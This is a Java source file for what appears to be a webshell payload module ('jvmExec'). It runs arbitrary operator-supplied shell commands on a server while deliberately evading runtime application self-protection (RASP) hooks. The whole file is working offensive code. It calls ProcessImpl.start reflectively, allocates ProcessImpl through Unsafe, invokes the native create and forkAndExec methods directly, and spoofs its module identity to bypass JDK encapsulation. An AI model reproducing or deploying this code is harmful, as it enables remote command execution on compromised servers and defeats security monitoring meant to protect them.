package shells.payloads.java.modules;

import java.io.ByteArrayOutputStream;
import java.io.InputStream;
import java.lang.reflect.Field;
import java.lang.reflect.Method;
import java.lang.reflect.Modifier;
import java.util.ArrayList;
import java.util.Map;

/**
 * JVM-level command execution (2026-11-28).
 *
 * Avoids every Java-layer hook point that RASP products instrument:
 *   L1 Runtime.exec            -> hooked by the oldest RASP
 *   L2 ProcessBuilder.start    -> hooked by most RASP
 *   L3 ProcessImpl.start       -> hooked by mainstream RASP (OpenRASP etc.)
 *   L4 ProcessImpl constructor -> hooked by the "java-layer limit" RASP
 *   L5 ProcessImpl native create / forkAndExec  -> NO bytecode, cannot be instrumented
 *                                              (unless the RASP uses NativeMethodPrefix)
 *
 * Strategy chain (first that works wins, per JDK/OS):
 *   S1  reflective static ProcessImpl.start(...)           (JDK 6-17; skips L1/L2)
 *   S2  Unsafe.allocateInstance(ProcessImpl) + reflective native create() (Windows)
 *       or forkAndExec() (Linux) + initStreams()           (skips L1-L4)
 *   S0  ProcessBuilder                                        (fallback, always available)
 *
 * Module contract (GSL5): equals(Map) receives parameters, toString() does the work
 * and stores the result bytes under params["result"].
 */
public class JvmExecModule implements Runnable {

    private Map parameterMap;
    private Map session;
    private InputStream readerStream;
    private ByteArrayOutputStream readerBuffer;

    private static final Object[] NOARGS = new Object[0];

    /** Module contract (payload.run()): parameters arrive via setSession, not equals(). */
    public void setSession(Map session) {
        this.parameterMap = session;
    }

    public void setServletRequest(Object servletRequest) {
        // not needed for command execution; kept for contract completeness
    }

    public String getModuleName() {
        return "jvmExec";
    }

    public boolean equals(Object obj) {
        if (obj instanceof Map) {
            this.parameterMap = (Map) obj;
            return true;
        }
        return false;
    }

    /** Plugin-style entry (evalClassName path): stores bytes under "result" for payload.run() to pick up. */
    public String toString() {
        try {
            byte[] r = execute();
            if (this.parameterMap != null) this.parameterMap.put("result", r);
            return new String(r);
        } catch (Throwable e) {
            return "Error: " + e;
        }
    }

    private String get(String k) {
        if (this.parameterMap == null) return null;
        Object v = this.parameterMap.get(k);
        if (v == null) return null;
        if (v instanceof byte[]) return new String((byte[]) v);
        return String.valueOf(v);
    }

    public byte[] execute() {
        try {
            String cmdLine = get("cmdLine");
            if (cmdLine == null || cmdLine.trim().isEmpty()) cmdLine = get("cmd");
            if (cmdLine == null || cmdLine.trim().isEmpty()) return "Missing cmdLine".getBytes();

            String mode = get("mode");
            if (mode == null) mode = "auto";

            String[] cmd;
            if (isWindows()) {
                cmd = new String[]{getComSpec(), "/c", cmdLine};
            } else {
                cmd = new String[]{"/bin/sh", "-c", cmdLine};
            }
            String dir = get("dir");
            if (dir == null || dir.trim().isEmpty()) dir = null;

            // Which strategies to try, in order
            ArrayList<String> chain = new ArrayList<String>();
            if ("pb".equalsIgnoreCase(mode) || "fallback".equalsIgnoreCase(mode)) {
                chain.add("pb");
            } else if ("unsafe".equalsIgnoreCase(mode)) {
                chain.add("unsafe");
            } else if ("reflect".equalsIgnoreCase(mode)) {
                chain.add("reflect");
            } else {
                // auto: deepest first, fall back on any failure
                chain.add("unsafe");
                chain.add("reflect");
                chain.add("pb");
            }

            Throwable last = null;
            for (String s : chain) {
                try {
                    byte[] out = "pb".equals(s) ? execPB(cmd, dir) : "reflect".equals(s) ? execReflect(cmd, dir) : execUnsafe(cmd, dir);
                    if (out != null) {
                        return ("[" + s + "] ").concat(new String(out)).getBytes();
                    }
                } catch (Throwable t) {
                    last = t;
                }
            }
            return ("All strategies failed. last=" + last).getBytes();
        } catch (Throwable e) {
            return ("Error: " + e).getBytes();
        }
    }

    private static boolean isWindows() {
        return System.getProperty("os.name", "").toLowerCase().contains("win");
    }

    private static String getComSpec() {
        String c = System.getenv("ComSpec");
        return (c == null || c.trim().isEmpty()) ? "cmd.exe" : c;
    }


    // ---------------- JDK 16+ strong encapsulation bypass ----------------
    // java.base does not "opens java.lang" to the unnamed module, so setAccessible on
    // ProcessImpl members throws InaccessibleObjectException. We re-point OUR class's
    // hidden "module" field (java.lang.Class.module) at java.base via Unsafe, so the
    // access check sees us as a member of the same module. Restored afterwards.
    private static Object savedModule;
    private static Object theUnsafe;

    private static Object unsafe() throws Exception {
        if (theUnsafe != null) return theUnsafe;
        Class<?> uc;
        try {
            uc = Class.forName("sun.misc.Unsafe");
        } catch (ClassNotFoundException cnf) {
            uc = Class.forName("jdk.internal.misc.Unsafe");
        }
        Field uf = uc.getDeclaredField("theUnsafe");
        uf.setAccessible(true);
        theUnsafe = uf.get(null);
        return theUnsafe;
    }

    private static boolean isOpen() {
        try {
            // JDK 9+: Class.getModule exists. JDK 6-8: no modules, nothing to open.
            Class.class.getMethod("getModule");
            return false;
        } catch (NoSuchMethodException noModules) {
            return true;
        }
    }

    /** Call before touching java.lang internals on JDK 16+; pair with closeBase(). */
    private static void openBase() {
        if (isOpen()) return;
        try {
            Object U = unsafe();
            Class<?> uc = U.getClass();
            // Class.module (hidden field) - getDeclaredField works, only setAccessible is blocked
            Field moduleField = Class.class.getDeclaredField("module");
            long off = ((Long) uc.getMethod("objectFieldOffset", Field.class).invoke(U, moduleField)).longValue();
            Object javaBase = String.class.getClass().getMethod("getModule").invoke(String.class.getClass());
            Method getAndSetObject = null;
            for (Method m : uc.getMethods()) {
                if (m.getName().equals("getAndSetObject") && m.getParameterTypes().length == 3) { getAndSetObject = m; break; }
            }
            if (getAndSetObject != null) {
                savedModule = getAndSetObject.invoke(U, JvmExecModule.class, Long.valueOf(off), javaBase);
            } else {
                Method getObject = uc.getMethod("getObject", Object.class, long.class);
                Method putObject = uc.getMethod("putObject", Object.class, long.class, Object.class);
                savedModule = getObject.invoke(U, JvmExecModule.class, Long.valueOf(off));
                putObject.invoke(U, JvmExecModule.class, Long.valueOf(off), javaBase);
            }
        } catch (Throwable ignore) {
            savedModule = null;
        }
    }

    private static void closeBase() {
        if (savedModule == null) return;
        try {
            Object U = unsafe();
            Class<?> uc = U.getClass();
            Field moduleField = Class.class.getDeclaredField("module");
            long off = ((Long) uc.getMethod("objectFieldOffset", Field.class).invoke(U, moduleField)).longValue();
            uc.getMethod("putObject", Object.class, long.class, Object.class).invoke(U, JvmExecModule.class, Long.valueOf(off), savedModule);
        } catch (Throwable ignore) {
        }
        savedModule = null;
    }

    // ---------------- S0: ProcessBuilder (fallback) ----------------
    private byte[] execPB(String[] cmd, String dir) throws Exception {
        ProcessBuilder pb = new ProcessBuilder(cmd);
        pb.redirectErrorStream(true);
        if (dir != null) pb.directory(new java.io.File(dir));
        return drain(pb.start());
    }

    // ---------------- S1: reflective ProcessImpl.start (skips Runtime/ProcessBuilder hooks) ----------------
    // JDK 6:   start(String[], Map, String, boolean)
    // JDK 7-17: start(String[], Map, String, ProcessBuilder.Redirect[], boolean)
    private byte[] execReflect(String[] cmd, String dir) throws Exception {
        openBase();
        try {
            return execReflect0(cmd, dir);
        } finally {
            closeBase();
        }
    }

    private byte[] execReflect0(String[] cmd, String dir) throws Exception {
        Class<?> impl = findProcessImpl();
        Method start = null;
        for (Method m : impl.getDeclaredMethods()) {
            if (!m.getName().equals("start")) continue;
            Class<?>[] p = m.getParameterTypes();
            if (!Modifier.isStatic(m.getModifiers())) continue;
            if (p.length == 4 && p[0] == String[].class && p[1] == Map.class && p[2] == String.class && p[3] == boolean.class) {
                m.setAccessible(true);
                Process pr = (Process) m.invoke(null, cmd, getProcessEnvironment(), dir, Boolean.TRUE);
                return drain(pr);
            }
            if (p.length == 5 && p[0] == String[].class && p[1] == Map.class && p[2] == String.class
                    && p[4] == boolean.class && p[3].isArray() && p[3].getName().contains("Redirect")) {
                m.setAccessible(true);
                // null redirects => start() uses {-1,-1,-1} => pipes (Redirect.PIPE for all three)
                Process pr = (Process) m.invoke(null, cmd, getProcessEnvironment(), dir, null, Boolean.TRUE);
                return drain(pr);
            }
        }
        throw new IllegalStateException("ProcessImpl.start not found");
    }

    // ---------------- S2: Unsafe.allocateInstance + native create/forkAndExec (skips constructor hooks) ----------------
    private byte[] execUnsafe(String[] cmd, String dir) throws Exception {
        openBase();
        try {
            return execUnsafe0(cmd, dir);
        } finally {
            closeBase();
        }
    }

    private byte[] execUnsafe0(String[] cmd, String dir) throws Exception {
        Class<?> impl = findProcessImpl();
        Class<?> unsafeClass;
        try {
            unsafeClass = Class.forName("sun.misc.Unsafe");
        } catch (ClassNotFoundException cnf) {
            unsafeClass = Class.forName("jdk.internal.misc.Unsafe");
        }
        Field uf = unsafeClass.getDeclaredField("theUnsafe");
        uf.setAccessible(true);
        Object U = uf.get(null);
        Method allocateInstance = unsafeClass.getMethod("allocateInstance", Class.class);
        Object proc = allocateInstance.invoke(U, impl);

        if (isWindows()) {
            return execUnsafeWindows(impl, proc, cmd, dir);
        } else {
            return execUnsafeLinux(impl, proc, cmd, dir);
        }
    }

    // Windows JDK 6-17: private static synchronized native long create(String cmdstr, String envblock, String path,
    //                                                                  long[] stdHandles, boolean redirectErrorStream)
    // create() fills the parent ends of the pipes back into stdHandles[] (any -1 becomes a real handle);
    // the constructor would then build stdin/stdout/stderr streams from them - we do the same with reflection.
    private byte[] execUnsafeWindows(Class<?> impl, Object proc, String[] cmd, String dir) throws Exception {
        StringBuilder env = new StringBuilder();
        for (Map.Entry<String, String> e : System.getenv().entrySet()) {
            env.append(e.getKey()).append('=').append(e.getValue()).append('\0');
        }
        env.append('\0');
        String cmdstr = buildCommandLine(cmd);
        long[] stdHandles = new long[]{-1L, -1L, -1L};
        Method create = null;
        for (Method m : impl.getDeclaredMethods()) {
            if (m.getName().equals("create") && Modifier.isNative(m.getModifiers())) {
                create = m;
                break;
            }
        }
        if (create == null) throw new IllegalStateException("native create not found");
        create.setAccessible(true);
        if (create.getParameterTypes().length == 7 && create.getParameterTypes()[4] == java.io.FileDescriptor.class) {
            // JDK 6 Windows: create(cmdstr, envblock, path, redirectErrorStream, fdIn, fdOut, fdErr)
            // Pipe handles are created on the Java side by the ctor via makePipe() -> FileDescriptor; we replicate:
            // pass fresh FileDescriptors for stdout/stderr/stdin; create() fills them with the parent pipe ends.
            java.io.FileDescriptor in = new java.io.FileDescriptor();
            java.io.FileDescriptor out = new java.io.FileDescriptor();
            java.io.FileDescriptor err = new java.io.FileDescriptor();
            Object h = create.invoke(null, cmdstr, env.toString(), dir, Boolean.TRUE, in, out, err);
            setLongField(proc, "handle", ((Number) h).longValue());
            setField(proc, "stdout_stream", new java.io.BufferedInputStream(new java.io.FileInputStream(out)));
            setField(proc, "stdin_stream", new java.io.BufferedOutputStream(new java.io.FileOutputStream(in)));
            setField(proc, "stderr_stream", new java.io.FileInputStream(err));
            return drain((Process) proc);
        }
        Object handleObj = create.invoke(null, cmdstr, env.toString(), dir, stdHandles, Boolean.TRUE);
        long handle = ((Number) handleObj).longValue();
        setLongField(proc, "handle", handle);

        // Build the streams the way the constructor does, but write FileDescriptor.handle directly with Unsafe
        // (the JDK's fdAccess is a package-private anonymous class -> not callable from our package even with module spoofing)
        java.io.FileDescriptor stdoutFd = newHandleFd(stdHandles[1]);
        if (stdoutFd != null) {
            setField(proc, "stdout_stream", new java.io.BufferedInputStream(new java.io.FileInputStream(stdoutFd)));
        }
        java.io.FileDescriptor stdinFd = newHandleFd(stdHandles[0]);
        if (stdinFd != null) {
            setField(proc, "stdin_stream", new java.io.BufferedOutputStream(new java.io.FileOutputStream(stdinFd)));
        }
        java.io.FileDescriptor stderrFd = newHandleFd(stdHandles[2]);
        if (stderrFd != null) {
            setField(proc, "stderr_stream", new java.io.FileInputStream(stderrFd));
        }
        return drain((Process) proc);
    }

    // Windows FileDescriptor carries a "long handle" field (JDK 8+). Set it with Unsafe so no reflective
    // access to the package-private fdAccess implementation is needed. Requires openBase() to be active.
    private static java.io.FileDescriptor newHandleFd(long handle) throws Exception {
        if (handle == -1L) return null;
        java.io.FileDescriptor fd = new java.io.FileDescriptor();
        Object U = unsafe();
        Class<?> uc = U.getClass();
        Field hf = java.io.FileDescriptor.class.getDeclaredField("handle");
        long off = ((Long) uc.getMethod("objectFieldOffset", Field.class).invoke(U, hf)).longValue();
        uc.getMethod("putLong", Object.class, long.class, long.class).invoke(U, fd, Long.valueOf(off), Long.valueOf(handle));
        return fd;
    }

    // Linux JDK 6-8: java.lang.UNIXProcess ; JDK 9-17: java.lang.ProcessImpl
    //   private native int forkAndExec(int mode, byte[] helperpath, byte[] prog, byte[] argBlock, int argc,
    //                                  byte[] envBlock, int envc, byte[] dir, int[] fds, boolean redirectErrorStream)
    //   void initStreams(int[] fds)              (JDK 6-10)
    //   void initStreams(int[] fds, boolean forceNullOutputStream)   (JDK 11-17)
    private byte[] execUnsafeLinux(Class<?> impl, Object proc, String[] cmd, String dir) throws Exception {
        Method forkAndExec = null;
        Method initStreams = null;
        for (Method m : impl.getDeclaredMethods()) {
            if (m.getName().equals("forkAndExec")) forkAndExec = m;
            if (m.getName().equals("initStreams")) initStreams = m;
        }
        if (forkAndExec == null) throw new IllegalStateException("forkAndExec not found");
        forkAndExec.setAccessible(true);

        // helperpath = jspawnhelper; located at <java.home>/lib/jspawnhelper (JDK 8: ../lib/jspawnhelper)
        byte[] helperpath = getJspawnHelperBytes();
        byte[] prog = toNullTerminated(cmd[0]);
        byte[] argBlock = toArgBlock(cmd);
        int argc = cmd.length;
        byte[] envBlock = toEnvBlock(System.getenv());
        int envc = System.getenv().size();
        byte[] dirb = dir == null ? null : toNullTerminated(dir);
        int[] fds = new int[]{-1, -1, -1};
        // mode: launchMechanism.ordinal()+1 ; LINUX default is POSIX_SPAWN(1) => 2 ; VFORK(2)=>3 ; FORK(0)=>1
        int mode = 2;
        try {
            String lm = System.getProperty("jdk.lang.Process.launchMechanism");
            if ("POSIX_SPAWN".equalsIgnoreCase(lm)) mode = 2;
            else if ("VFORK".equalsIgnoreCase(lm)) mode = 3;
            else if ("FORK".equalsIgnoreCase(lm)) mode = 1;
        } catch (Throwable ignore) {
        }

        Object pid = forkAndExec.invoke(proc, Integer.valueOf(mode), helperpath, prog, argBlock, Integer.valueOf(argc),
                envBlock, Integer.valueOf(envc), dirb, fds, Boolean.TRUE);
        setIntField(proc, "pid", ((Integer) pid).intValue());

        if (initStreams == null) throw new IllegalStateException("initStreams not found");
        initStreams.setAccessible(true);
        if (initStreams.getParameterTypes().length == 1) {
            initStreams.invoke(proc, (Object) fds);
        } else {
            initStreams.invoke(proc, fds, Boolean.FALSE);
        }
        return drain((Process) proc);
    }

    private static byte[] getJspawnHelperBytes() throws Exception {
        String home = System.getProperty("java.home");
        java.io.File f = new java.io.File(home, "lib/jspawnhelper");
        if (!f.exists()) f = new java.io.File(home, "../lib/jspawnhelper");
        if (!f.exists()) f = new java.io.File(home, "bin/jspawnhelper");
        return toNullTerminated(f.exists() ? f.getAbsolutePath() : "/usr/bin/true");
    }

    private static byte[] toNullTerminated(String s) throws Exception {
        return (s + "\0").getBytes("UTF-8");
    }

    private static byte[] toArgBlock(String[] cmd) throws Exception {
        StringBuilder sb = new StringBuilder();
        for (String c : cmd) sb.append(c).append('\0');
        return sb.toString().getBytes("UTF-8");
    }

    private static byte[] toEnvBlock(Map<String, String> env) throws Exception {
        StringBuilder sb = new StringBuilder();
        for (Map.Entry<String, String> e : env.entrySet()) sb.append(e.getKey()).append('=').append(e.getValue()).append('\0');
        return sb.toString().getBytes("UTF-8");
    }

    private static String buildCommandLine(String[] cmd) {
        // ProcessImpl.createCommandLine(verificationType, cmdarray) - we need the quoted form; replicate the
        // simple path: join with spaces, quote args containing spaces.
        StringBuilder sb = new StringBuilder();
        for (int i = 0; i < cmd.length; i++) {
            if (i > 0) sb.append(' ');
            String a = cmd[i];
            if (a.indexOf(' ') >= 0 || a.indexOf('\t') >= 0) {
                sb.append('"').append(a).append('"');
            } else {
                sb.append(a);
            }
        }
        return sb.toString();
    }


    // java.lang.ProcessEnvironment (package-private): start() casts the Map to this class.
    // System.getenv() returns an UnmodifiableMap wrapper, so we fetch the real "theEnvironment" field.
    private static Map getProcessEnvironment() throws Exception {
        try {
            Class<?> pe = Class.forName("java.lang.ProcessEnvironment");
            for (String name : new String[]{"theEnvironment", "theUnmodifiableEnvironment"}) {
                try {
                    Field f = pe.getDeclaredField(name);
                    f.setAccessible(true);
                    Object v = f.get(null);
                    if (v instanceof Map) return (Map) v;
                } catch (NoSuchFieldException ignore) {
                }
            }
        } catch (Throwable ignore) {
        }
        return System.getenv();
    }

    private static Class<?> findProcessImpl() throws ClassNotFoundException {
        try {
            return Class.forName("java.lang.ProcessImpl");
        } catch (ClassNotFoundException e) {
            return Class.forName("java.lang.UNIXProcess");
        }
    }

    private static void setLongField(Object o, String name, long v) throws Exception {
        Field f = findField(o.getClass(), name);
        if (f == null) return;
        f.setAccessible(true);
        if (f.getType() == long.class) f.setLong(o, v);
        else f.set(o, Long.valueOf(v));
    }

    private static void setIntField(Object o, String name, int v) throws Exception {
        Field f = findField(o.getClass(), name);
        if (f == null) return;
        f.setAccessible(true);
        f.setInt(o, v);
    }

    private static void setField(Object o, String name, Object v) throws Exception {
        Field f = findField(o.getClass(), name);
        if (f == null) return;
        f.setAccessible(true);
        f.set(o, v);
    }

    private static Field findField(Class<?> c, String name) {
        while (c != null && c != Object.class) {
            try {
                return c.getDeclaredField(name);
            } catch (NoSuchFieldException e) {
                c = c.getSuperclass();
            }
        }
        return null;
    }

    // ---------------- output draining (daemon thread; same pattern as CommandExecModule) ----------------
    private byte[] drain(Process p) throws Exception {
        this.readerStream = p.getInputStream();
        this.readerBuffer = new ByteArrayOutputStream();
        Thread t = new Thread(this, "jvmexec-out");
        t.setDaemon(true);
        t.start();
        long deadline = System.currentTimeMillis() + 120000L;
        boolean done = false;
        while (System.currentTimeMillis() < deadline) {
            try {
                p.exitValue();
                done = true;
                break;
            } catch (IllegalThreadStateException notYet) {
                try { Thread.sleep(50L); } catch (InterruptedException ie) { break; }
            }
        }
        if (!done) {
            try { p.destroy(); } catch (Throwable ignore) { }
            return "timeout: process did not exit in 120s".getBytes();
        }
        t.join(5000L);
        return this.readerBuffer.toByteArray();
    }

    /** Runnable.run: drains readerStream into readerBuffer (the output pump thread body). */
    public void run() {
        try {
            byte[] b = new byte[8192];
            int n;
            while ((n = this.readerStream.read(b)) > 0) this.readerBuffer.write(b, 0, n);
            this.readerStream.close();
        } catch (Throwable ignore) {
        }
    }
}
